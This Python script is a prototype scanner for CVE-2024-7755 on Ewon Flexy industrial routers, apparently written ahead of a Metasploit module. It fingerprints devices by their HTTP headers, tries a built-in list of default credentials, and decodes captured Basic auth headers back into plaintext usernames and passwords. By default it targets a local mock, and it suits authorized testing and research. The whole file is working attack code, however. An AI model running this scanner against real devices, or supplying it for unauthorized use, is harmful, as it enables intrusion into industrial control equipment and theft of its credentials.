#!/usr/bin/env python3
"""
Ewon Flexy Scanner Prototype
Demonstrates the logic that will eventually be ported to a Metasploit
auxiliary module for CVE-2024-7755.

Steps performed:
  1. Fingerprint the target by examining HTTP headers
  2. Attempt known default credentials
  3. If successful, surface the base64-encoded Authorization header
     that would appear in captured traffic (the CVE-2024-7755 payload)
  4. Decode a captured Authorization header back into plaintext creds

Run the mock first (python3 ewon_flexy_mock.py), then run this.
Usage: python3 ewon_scanner_prototype.py [target_url]
"""

import base64
import sys
import requests

DEFAULT_CREDS = [
    ('adm', 'adm'),
    ('adm', 'admin'),
    ('usr', 'usr'),
    ('adm', ''),
]

FINGERPRINT_PATHS = ['/', '/rcgi.bin/ParamForm', '/config.txt']


def fingerprint(target):
    """
    Determine if the target is an Ewon Flexy.

    Ewon devices return 'eWON' in the Server header and use 'eWON' as
    the Basic auth realm. Either is sufficient for a positive match.
    """
    for path in FINGERPRINT_PATHS:
        try:
            r = requests.get(f'{target}{path}', timeout=5, allow_redirects=False)
        except requests.exceptions.RequestException as e:
            continue

        server = r.headers.get('Server', '')
        realm = r.headers.get('WWW-Authenticate', '')

        if 'eWON' in server or 'eWON' in realm:
            return True, {
                'path': path,
                'server_header': server,
                'auth_realm': realm,
                'status_code': r.status_code,
            }
    return False, {}


def try_default_creds(target):
    """
    Walk the default credentials list and report the first success.
    Also returns the Basic auth header that was sent, since the CVE
    is specifically about that header being sniffable.
    """
    for user, password in DEFAULT_CREDS:
        try:
            r = requests.get(target, auth=(user, password), timeout=5)
        except requests.exceptions.RequestException:
            continue

        if r.status_code == 200:
            raw = f'{user}:{password}'.encode()
            encoded = base64.b64encode(raw).decode()
            return {
                'success': True,
                'username': user,
                'password': password,
                'wire_header': f'Authorization: Basic {encoded}',
            }
    return {'success': False}


def decode_captured_basic_auth(header_value):
    """
    Given a captured Authorization header, recover the plaintext creds.
    This models what an attacker does after sniffing the traffic.
    """
    if header_value.startswith('Basic '):
        header_value = header_value.split(' ', 1)[1]
    try:
        decoded = base64.b64decode(header_value).decode('utf-8')
        user, password = decoded.split(':', 1)
        return user, password
    except Exception:
        return None, None


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8080'
    print(f'[*] Target: {target}')

    print(f'[*] Fingerprinting...')
    is_ewon, info = fingerprint(target)
    if not is_ewon:
        print(f'[-] Target does not appear to be an Ewon Flexy')
        sys.exit(1)

    print(f'[+] Ewon Flexy detected')
    print(f'    Matched path:  {info["path"]}')
    print(f'    Server header: {info["server_header"]}')
    print(f'    Auth realm:    {info["auth_realm"]}')
    print()

    print(f'[*] Testing default credentials...')
    result = try_default_creds(target)
    if not result['success']:
        print(f'[-] No default credentials worked')
        return

    print(f'[+] Valid credentials: {result["username"]}:{result["password"]}')
    print()
    print(f'[!] CVE-2024-7755: credentials travel as base64 on the wire')
    print(f'    {result["wire_header"]}')
    print()

    # Demonstrate the decode step that an attacker sniffing traffic does
    print(f'[*] Simulating attacker-side decode of captured traffic...')
    captured = result['wire_header'].split(': ', 1)[1]
    user, pw = decode_captured_basic_auth(captured)
    print(f'[+] Decoded from captured header: {user}:{pw}')


if __name__ == '__main__':
    main()
